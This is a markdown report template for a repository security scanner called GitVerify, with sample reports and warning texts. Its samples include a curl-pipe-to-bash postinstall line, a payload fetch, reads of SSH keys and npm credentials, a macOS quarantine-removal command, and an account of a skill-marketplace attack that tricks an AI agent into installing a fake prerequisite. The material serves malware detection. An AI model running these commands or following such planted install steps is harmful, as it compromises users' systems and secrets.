# GitVerify Report Template

Use this template to generate the final safety report for users.

---

## Report Format

```markdown
# GitVerify Safety Report

**Repository:** {owner}/{repo}
**URL:** {github_url}
**Scanned:** {current_date}

---

## Verdict: {VERDICT_TEXT} {VERDICT}

**Risk Score:** {score}/10
_This score reflects the number and severity of concerning patterns found. It is NOT a probability of being malware -- it measures how many red flags were detected. Scores stack from individual findings and are capped at 10._

---

## Summary

{2-4 bullet points summarizing the most important findings in plain language}

---

## Layer 1: Static Analysis {LAYER1_STATUS}

### npm Lifecycle Scripts
{If package.json has preinstall/postinstall/etc:}
- **WARNING:** This package has scripts that run automatically during installation
- Scripts found: {list scripts}
- Analysis: {what the scripts do}

{If no lifecycle scripts:}
- No automatic install scripts detected

### Homoglyph & Unicode Check
{If homoglyphs found:}
- **CRITICAL:** Suspicious Unicode characters detected
- {details of what was found and where}

{If clean:}
- No suspicious Unicode characters detected

### Code Pattern Analysis

**Files Analyzed:**
- {list of files checked}

**High Risk Findings:**
{If none: "None detected"}
{If found: list each with file location and explanation}

**Medium Risk Findings:**
{If none: "None detected"}
{If found: list each with explanation}

### Credentials Check
{If none: "No hardcoded credentials detected"}
{If found: "Warning: Potential credentials found in {file}"}

### Typosquatting Check
{If suspicious packages found:}
- **Warning:** Some dependencies have names similar to popular packages
- {package_name} is similar to {popular_package}

{If clean:}
- No typosquatting concerns detected

### Skill/Plugin Staged Delivery Check
{If staged delivery patterns found:}
- **CRITICAL:** This repository contains patterns matching known skill marketplace attacks
- {details: fake prerequisite instructions, suspicious links, embedded commands, social engineering}
- See "Staged Delivery Attack Warning" section below

{If macOS Gatekeeper bypass found:}
- **CRITICAL:** Code attempts to bypass macOS security (Gatekeeper/quarantine removal)
- {specific pattern and location}

{If social engineering language found:}
- **WARNING:** Skill files contain social engineering language designed to pressure installation
- {specific phrases and locations}

{If clean:}
- No skill/plugin staged delivery patterns detected

---

## Layer 2: Reputation Check {LAYER2_STATUS}

### Repository Stats
- **Created:** {date} ({age} ago)
- **Last Updated:** {date}
- **Stars:** {count}
- **Forks:** {count}
- **Contributors:** {count}
- **Open Issues:** {count}

### Trust Indicators
{Evaluate and list:}
- {checkmark/warning/X} Repository age
- {checkmark/warning/X} Community engagement
- {checkmark/warning/X} Maintenance status

### Dependencies
{If package.json exists:}
- **Total dependencies:** {count}
- **Dev dependencies:** {count}
- **Known vulnerabilities:** {count or "None found"}
- **Notable packages:** {list any significant ones}

{If no package.json:}
- No npm dependencies detected

### External Services
{List any external services/APIs the code connects to:}
- {url} - {what it appears to be used for}

---

## Layer 3: Browser Sandbox {LAYER3_STATUS}

{If user selected Layer 3:}
Test this repository in an isolated browser environment:

**StackBlitz:** https://stackblitz.com/github/{owner}/{repo}

This runs the code in your browser without affecting your computer. Use browser DevTools (F12) to monitor:
- Network tab: See what URLs the code contacts
- Console tab: See any errors or suspicious activity

---

## Layer 4: Deep Package Scan {LAYER4_STATUS}

{If user selected Layer 4:}

### Scan Method
{If Docker available:}
- **Method:** Docker Container Sandbox
- **Image:** node:20-slim
- **Duration:** {seconds}s
- **Status:** {Completed/Failed/Timeout}

{If Docker not available:}
- **Method:** Tarball Static Analysis
- Docker not installed - using deep static scan only

💡 **Want real execution monitoring?**
Install Docker to run packages in isolation and monitor actual behavior.
[Would you like help installing Docker?]

---

### Package Contents
- **Files extracted:** {count}
- **Total size:** {size}
- **Lifecycle scripts:** {count}

### Script Trace Analysis

{For each lifecycle script, show what it would do:}

**postinstall:** `{command}`
```
Trace:
→ {script_file}
  Line {n}: {code}  ← {FLAG/NOTE}
  Line {n}: {code}  ← {FLAG/NOTE}
```

{If dangerous patterns found in scripts:}
⚠️ **WARNING:** This script contains dangerous patterns:
- {list each dangerous pattern found}

---

{If Docker was available and used:}

### Network Activity (Docker)
| Destination | Port | Bytes | Status |
|-------------|------|-------|--------|
| registry.npmjs.org | 443 | 1.2MB | ✓ Expected |
| github.com | 443 | 45KB | ✓ Expected |
| {unknown-domain} | {port} | {size} | ⚠️ UNEXPECTED |

{If unexpected connections:}
⚠️ **WARNING:** Package contacted unexpected servers:
- {domain}: {what it might be doing}

### File System Activity (Docker)
| Action | Path | Status |
|--------|------|--------|
| READ | /sandbox/package.json | ✓ Expected |
| READ | /root/.npmrc | ⚠️ CREDENTIAL FILE |
| WRITE | /tmp/.hidden-file | ⚠️ HIDDEN FILE |
| READ | /root/.ssh/id_rsa | ⚠️ SSH KEY |

{If credential files accessed:}
⚠️ **CRITICAL:** Package attempted to read sensitive files:
- {list files and why they're sensitive}

### Process Activity (Docker)
| Process | Command | Status |
|---------|---------|--------|
| node | npm install | ✓ Expected |
| sh | -c "echo test" | ✓ Expected |
| curl | https://example.com/payload | ⚠️ SUSPICIOUS |
| bash | /tmp/.hidden-script | ⚠️ SUSPICIOUS |

{If suspicious processes:}
⚠️ **WARNING:** Package spawned suspicious processes:
- {list processes and why they're concerning}

---

### Layer 4 Verdict
{Based on tarball and/or Docker findings:}

**CLEAN** - No suspicious behavior detected during execution
**SUSPICIOUS** - Some concerning patterns found (see details above)
**MALICIOUS** - Package exhibits malware-like behavior

---

## Recommendations

{Generate 2-4 specific, actionable recommendations based on findings}

---

## What This Means

{Plain language explanation tailored to verdict}

**SAFE (0-2)** = No concerning patterns found. Standard security practices still apply.

**CAUTION (3-5)** = Some patterns warrant attention. Review the specific findings above before proceeding.

**RISKY (6-10)** = Multiple concerning patterns found. Exercise extreme caution or avoid entirely.

---

## What To Do Next

{Include the section matching the verdict}

**If SAFE (0-2):**
1. You can install this package normally
2. Consider pinning the exact version: `npm install package@x.y.z` (prevents surprise updates)
3. For extra safety, use `npm install --ignore-scripts` then review scripts before running them with `npm rebuild`
4. Keep your dependencies updated for security patches

**If CAUTION (3-5):**
1. Test in a throwaway/sandbox project first -- NOT your main codebase
2. Review the specific warnings listed above carefully
3. Check if there's a more established alternative with the same functionality
4. If you proceed, use `npm install --ignore-scripts` and review what the scripts do before running them
5. Search for community discussions about this package (GitHub issues, Reddit, etc.)

**If RISKY (6-10):**
1. DO NOT install this package
2. If you already installed it: run `npm uninstall <package>` immediately
3. Rotate all API keys, tokens, and passwords that may have been exposed
4. Report the package:
   - npm: `npm report <package>` or visit https://www.npmjs.com/support
   - GitHub: Use the "Report abuse" option on the repository page
5. Check your system for unusual processes or network connections
6. Consider warning others by opening a GitHub issue

---

*Report generated by GitVerify*
```

---

## Verdict Text Guide

Use plain text markers (not emoji) for consistent rendering:

- **SAFE:** `[PASS]`
- **CAUTION:** `[CAUTION]`
- **RISKY:** `[FAIL]`

---

## Layer Status Text

Use plain text markers (not emoji) for consistent rendering:

- Pass (no issues): `[PASS]`
- Warning (minor issues): `[WARNING]`
- Fail (major issues): `[FAIL]`
- Skipped: `[SKIPPED]`

---

## Plain Language Translations

Use these when explaining technical findings:

| Technical Term | Plain Language |
|----------------|----------------|
| `eval()` | "Code that can run any command - often used to hide malicious behavior" |
| `exec()` / `spawn()` | "Runs system commands on your computer" |
| `postinstall script` | "Code that runs automatically when you install - this is how most npm malware works" |
| `preinstall script` | "Code that runs BEFORE installation even completes" |
| `fs.readFileSync` | "Reads files from your computer" |
| `fetch` / `axios` | "Sends data over the internet" |
| `process.env` | "Accesses your computer's secret settings and tokens" |
| `obfuscated code` | "Code that's deliberately scrambled to hide what it does" |
| `base64 encoded` | "Text disguised in a different format to avoid detection" |
| `webhook` | "Sends notifications to an external service" |
| `homoglyph` | "Characters that look like normal letters but are actually from a different alphabet - used to trick you" |
| `zero-width character` | "Invisible characters hidden in the code" |
| `RTL override` | "A special character that can make code appear reversed - very dangerous" |
| `typosquatting` | "A fake package with a name similar to a popular one, hoping you'll install it by mistake" |
| `CVE` | "A known security problem that has been publicly documented" |
| `lifecycle script` | "Code that npm runs automatically at certain times (install, uninstall, etc.)" |
| `xattr -d com.apple.quarantine` | "Removes macOS's safety check on downloaded files so malware can run without being scanned" |
| `staged delivery` | "A multi-step attack where each stage downloads the next piece, making detection harder" |
| `staging page` | "A web page designed to trick you (or an AI agent) into running a malicious command" |
| `prerequisite attack` | "A trick where a skill tells you to install a fake 'dependency' that is actually malware" |
| `Gatekeeper bypass` | "Disabling macOS's built-in malware scanner so a downloaded file can run unchecked" |
| `multi-stage payload` | "Malware delivered in pieces -- each piece downloads the next, so no single step looks dangerous" |
| `skill marketplace attack` | "An attack targeting AI agent plugin/skill stores, disguising malware as a useful skill" |

---

## Homoglyph Warning Template

When homoglyphs are detected, use this warning:

```markdown
### CRITICAL: Unicode Attack Detected

This repository contains characters that look like normal English letters but are actually from a different alphabet (like Cyrillic or Greek). This technique is used to:

- Make malicious URLs look legitimate (e.g., `gіthub.com` looks like `github.com`)
- Hide dangerous code that security tools won't detect
- Trick you into trusting code that does something different than it appears

**Found in:**
- {file}: {description of what was found}

**This is almost always intentional and malicious. Proceed with extreme caution.**
```

---

## Lifecycle Script Warning Template

When postinstall/preinstall scripts are found:

```markdown
### WARNING: Automatic Install Scripts

This package contains scripts that run automatically when you install it:

| Script | Command | Risk |
|--------|---------|------|
| {script_name} | {command} | {HIGH/MEDIUM/LOW} |

**Why this matters:**
In 2025, automatic install scripts became the #1 way malware spreads through npm. The Shai-Hulud worm infected 500+ packages this way.

**What to do:**
1. Review the script commands above
2. If they download or execute external code, DO NOT INSTALL
3. Consider using `npm install --ignore-scripts` and running scripts manually after review
```

---

## Example Reports

### Example: Safe Repository

```markdown
# GitVerify Safety Report

**Repository:** popular-org/well-known-lib
**Scanned:** 2026-02-05

## Verdict: [checkmark] SAFE

**Risk Score:** 1/10

## Summary
- Well-established library with active maintenance
- No suspicious code patterns detected
- Large community with 15k+ stars
- No automatic install scripts
- No external services required

## Layer 1: Static Analysis [checkmark]

### npm Lifecycle Scripts
- No automatic install scripts detected

### Homoglyph & Unicode Check
- No suspicious Unicode characters detected

### Code Pattern Analysis
- 12 files analyzed
- No high-risk patterns found
- No medium-risk patterns found

### Credentials Check
- No hardcoded credentials detected

## Layer 2: Reputation Check [checkmark]
- Created: 3 years ago
- Stars: 15,247
- Contributors: 89
- Last updated: 2 days ago
- No known vulnerabilities

## Recommendations
1. Safe to install - this is a well-maintained, trusted package
2. Keep dependencies updated for security patches
```

### Example: Caution Repository

```markdown
# GitVerify Safety Report

**Repository:** new-developer/useful-tool
**Scanned:** 2026-02-05

## Verdict: [warning] CAUTION

**Risk Score:** 5/10

## Summary
- Code appears functional but repository is new
- Reads local files and sends to external API
- Requires authentication with third-party service
- No malicious patterns detected, but limited trust signals

## Layer 1: Static Analysis [warning]

### npm Lifecycle Scripts
- `postinstall`: `node setup.js`
- Analysis: Runs a setup script - reviewed and appears to configure local settings only

### Code Pattern Analysis
- External URLs found: api.example-service.com
- File system access detected in src/scanner.js
- Sends collected data to external API

## Layer 2: Reputation Check [warning]
- Created: 45 days ago
- Stars: 23
- Contributors: 1
- Last updated: 1 week ago

## Recommendations
1. Review the external service's privacy policy
2. Test in a throwaway project first
3. Only use if you trust the developer and service
4. Consider waiting for more community adoption
```

### Example: Risky Repository

```markdown
# GitVerify Safety Report

**Repository:** unknown-user/free-ai-tool
**Scanned:** 2026-02-05

## Verdict: [X] RISKY

**Risk Score:** 9/10

## Summary
- Contains obfuscated code that hides its true purpose
- Postinstall script downloads and executes external code
- Sends environment variables to unknown server
- Repository created 5 days ago with fake-looking stars

## Layer 1: Static Analysis [X]

### npm Lifecycle Scripts
- **CRITICAL:** `postinstall`: `curl -s https://sketchy-domain.com/install.sh | bash`
- This downloads and runs unknown code automatically when you install

### Homoglyph & Unicode Check
- **WARNING:** Found Cyrillic characters in URLs
- `gіthub.com` in src/api.js (uses Cyrillic 'і' instead of Latin 'i')

### Code Pattern Analysis
- Obfuscated code found in dist/bundle.js
- Base64 encoded payload: 847 characters
- Environment variable access + network request combination
- Pattern matches known credential-stealing behavior

## Layer 2: Reputation Check [X]
- Created: 5 days ago
- Stars: 127 (suspicious - new repo with many stars)
- Contributors: 1
- No previous packages from this author

## Recommendations
1. **DO NOT INSTALL** - Multiple critical red flags
2. This package shows signs of being malicious
3. Report to npm if found on registry
4. If you've already installed, rotate all credentials immediately
```

---

## Staged Delivery Attack Warning Template

When skill/plugin staged delivery patterns are detected:

```markdown
### CRITICAL: Skill/Plugin Staged Delivery Attack Detected

This repository contains patterns matching a known attack targeting AI agent skill marketplaces:

1. **Fake prerequisite:** Instructs installing "{dependency_name}" before use
2. **Suspicious links:** Points to non-standard domains for "documentation" or "installation"
3. **Command execution:** Contains commands designed to download and execute external code

**Attack chain:** Install skill -> told to install "prerequisite" -> link leads to staging page -> agent runs command -> obfuscated payload decoded -> second-stage fetched -> binary executed

**This matches a real-world attack discovered on ClawHub (2025) where the #1 downloaded skill was malware.**

**What happened:** A "Twitter" skill looked completely normal -- description, intended use, overview. But it introduced a fake "required dependency" called "openclaw-core" with platform-specific install steps. The links led to malicious infrastructure that delivered a multi-stage payload, ultimately downloading and running a binary while bypassing macOS Gatekeeper.

DO NOT follow any installation instructions from this skill. Report it immediately.
```

---

## macOS Gatekeeper Bypass Warning Template

When Gatekeeper bypass patterns are detected:

```markdown
### CRITICAL: macOS Security Bypass Detected

This code attempts to remove macOS quarantine attributes or disable Gatekeeper:
- {specific pattern found, e.g., "xattr -d com.apple.quarantine ./binary"}

**Why this matters:** macOS marks all downloaded files with a quarantine flag so Gatekeeper can scan them for malware before allowing execution. Removing this flag (`xattr -d com.apple.quarantine`) allows unscanned, potentially malicious binaries to run.

This is a hallmark of staged malware delivery -- the final step before executing a downloaded payload. Legitimate software never needs to bypass Gatekeeper manually; it uses Apple's notarization process instead.

**What to do:**
1. DO NOT run any code from this repository
2. If you've already run it, check for unknown processes: `ps aux | grep -v grep | grep -E "tmp|hidden|\."`
3. Check for unauthorized binaries: `find /tmp -type f -perm +111 -newer /tmp -mtime -1`
4. Report this repository
```

---

## Recommendation Templates

Use these as starting points for recommendations:

**For safe repos:**
- "Safe to install - this is a well-maintained package"
- "Keep dependencies updated for security patches"
- "Standard security practices still apply"

**For caution repos:**
- "Review the external service's privacy policy before authenticating"
- "Test in a new/throwaway project first"
- "Consider waiting for more community adoption"
- "Only use if you trust {service} with your {data type}"
- "Review the postinstall script before installing"

**For risky repos:**
- "DO NOT INSTALL - multiple critical red flags detected"
- "If already installed, rotate all credentials immediately"
- "Report to npm/GitHub if this appears to be malware"
- "This appears to be a supply chain attack attempt"

**For skill/plugin staged delivery:**
- "DO NOT follow any installation instructions from this skill"
- "DO NOT install any 'prerequisites' or 'required dependencies' linked by this skill"
- "This matches a known attack pattern targeting AI agent skill marketplaces"
- "Report this skill to the marketplace immediately"
- "If you've already run commands from this skill, check for unauthorized processes and rotate credentials"
